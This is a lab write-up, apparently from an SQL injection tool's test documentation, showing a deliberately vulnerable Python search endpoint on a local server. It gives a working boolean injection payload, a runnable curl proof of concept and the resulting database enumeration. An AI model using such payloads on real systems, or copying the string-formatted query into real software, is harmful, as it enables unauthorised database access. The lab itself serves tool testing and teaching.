# LAB-04 — Injection through a POST body parameter

**Target** `POST http://127.0.0.1:8000/mysql/search`, body `q=Mouse`
**Transcript** [`../transcripts/LAB-04-mysql-post-body.txt`](../transcripts/LAB-04-mysql-post-body.txt)

## The sink

```python
term = request.form.get("q", "")
q = "SELECT id,name,category,price FROM products WHERE name LIKE '%%%s%%'" % term
```

A **string** context this time, inside a `LIKE`, so the payload has to close the
quote itself and neutralise the trailing `%'`.

## The run

```sh
sqlex -u "http://127.0.0.1:8000/mysql/search" -d "q=Mouse" -t B -b \
      --flush-session --threads 8 --current-db --dbs
```

## Result

```
[INFO] testing 'POST' parameter 'q'
[SUCCESS] 'q' is vulnerable
  Payload  : ' AND 06516=6516-- wXyW

[POC] curl -sS -k -i -X POST --data-raw 'q=Mouse%27%20AND%2006516%3D6516--%20wXyW' \
      'http://127.0.0.1:8000/mysql/search'

[INFO] current database: 'shop'
[INFO] available databases:
  [1] mysql   [2] information_schema   [3] performance_schema
  [4] sys     [5] shop                 [6] legacy_hr
```

The prefix `'` closes the literal and `-- wXyW` comments out the rest of the
`LIKE` pattern, including the `%'` the application appended. sqlex found the
right prefix/suffix pair by trying them rather than being told the context.

## What this proves

- POST bodies are treated as a first-class injection point: the parameter is
  parsed out of the body, the payload is placed in it, and the body is re-encoded.
- The emitted PoC is a complete, runnable `curl` with `-X POST --data-raw`.
- Boolean extraction works identically to LAB-01 through a different transport
  (529 requests, 2.8s).
